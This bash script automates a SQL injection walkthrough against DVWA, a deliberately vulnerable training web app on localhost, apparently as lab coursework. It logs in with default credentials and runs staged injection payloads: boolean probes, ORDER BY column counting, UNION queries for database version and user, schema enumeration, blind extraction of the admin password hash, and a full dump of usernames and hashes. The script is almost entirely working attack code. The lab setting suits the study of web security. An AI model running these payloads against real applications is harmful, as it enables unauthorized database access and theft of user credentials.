#!/bin/bash
# Live DVWA High-security SQL Injection walk-through (Part C).
# Logs in, sets security=High, then runs each stage's payload through the
# session-input -> sqli pipeline and prints the <pre> feedback.
set -u
BASE="http://127.0.0.1/DVWA"
CURL="/c/xampp/php/php.exe"   # not used; placeholder
CJ="$(dirname "$0")/dvwa_cookies.txt"
rm -f "$CJ"

tok() { grep -oE "[0-9a-f]{32}" | head -1; }

# ---- 1. Login as admin/password ----
T=$(curl -s -c "$CJ" "$BASE/login.php" | grep user_token | tok)
curl -s -b "$CJ" -c "$CJ" -o /dev/null \
  --data-urlencode "username=admin" --data-urlencode "password=password" \
  --data-urlencode "Login=Login" --data-urlencode "user_token=$T" \
  "$BASE/login.php"

# ---- 2. Set security level to High ----
T2=$(curl -s -b "$CJ" -c "$CJ" "$BASE/security.php" | grep user_token | tok)
curl -s -b "$CJ" -c "$CJ" -o /dev/null \
  --data-urlencode "security=high" --data-urlencode "seclev_submit=Submit" \
  --data-urlencode "user_token=$T2" \
  "$BASE/security.php"
echo "Security cookie now: $(grep -i security "$CJ" | awk '{print $NF}')"
echo "============================================================"

# inject <payload> : set session id then read the sqli page feedback
inject() {
  curl -s -b "$CJ" -c "$CJ" -o /dev/null \
    --data-urlencode "id=$1" --data-urlencode "Submit=Submit" \
    "$BASE/vulnerabilities/sqli/session-input.php"
  local out
  out=$(curl -s -b "$CJ" -c "$CJ" "$BASE/vulnerabilities/sqli/" \
    | sed 's/<br \/>/\n/g; s#</pre>#\n#g; s/<pre>/\n/g' \
    | grep -E "ID:|First name:|Surname:|Something went wrong" )
  if [ -z "$out" ]; then echo "   (no row returned  -> FALSE / empty)"; else echo "$out" | sed 's/^/   /'; fi
}

run() { echo; echo ">>> PAYLOAD: $1"; echo "    $2"; inject "$1"; }

echo "### STAGE 2 - Confirm injectability ###"
run "'"                         "Quote probe: breaks the SQL syntax"
run "1' AND '1'='1"             "Boolean TRUE condition"
run "1' AND '1'='2"             "Boolean FALSE condition"

echo; echo "### STAGE 3 - Column count via ORDER BY ###"
run "1' ORDER BY 1 -- -"        "order by 1 : OK"
run "1' ORDER BY 2 -- -"        "order by 2 : OK"
run "1' ORDER BY 3 -- -"        "order by 3 : error => only 2 columns"

echo; echo "### STAGE 4 - Identify the back end ###"
run "' UNION SELECT @@version, @@version_comment #"   "DBMS version + comment"
run "' UNION SELECT database(), user() #"             "current database + db user"

echo; echo "### STAGE 5 - Enumerate the schema ###"
run "' UNION SELECT table_name, table_schema FROM information_schema.tables WHERE table_schema=database() #"  "tables in current db"
run "' UNION SELECT column_name, data_type FROM information_schema.columns WHERE table_schema=database() AND table_name=0x7573657273 #"  "columns of users (0x7573657273='users')"

echo; echo "### STAGE 6 - Blind boolean extraction (admin hash length + 1st char) ###"
run "1' AND LENGTH((SELECT password FROM users WHERE user=0x61646d696e))>16 -- -"  "len > 16 ?"
run "1' AND LENGTH((SELECT password FROM users WHERE user=0x61646d696e))>32 -- -"  "len > 32 ?"
run "1' AND LENGTH((SELECT password FROM users WHERE user=0x61646d696e))>31 -- -"  "len > 31 ?  (=> length is 32)"
run "1' AND SUBSTRING((SELECT password FROM users WHERE user=0x61646d696e),1,1)=0x35 -- -"  "1st hash char = '5' (0x35) ?"
run "1' AND SUBSTRING((SELECT password FROM users WHERE user=0x61646d696e),1,1)=0x34 -- -"  "1st hash char = '4' (0x34) ?  (control: FALSE)"

echo; echo "### STAGE 7 - Full UNION dump of all users + hashes ###"
run "' UNION SELECT user, password FROM users #"   "dump username:hash for every row"

echo; echo "============================================================"
echo "DONE."
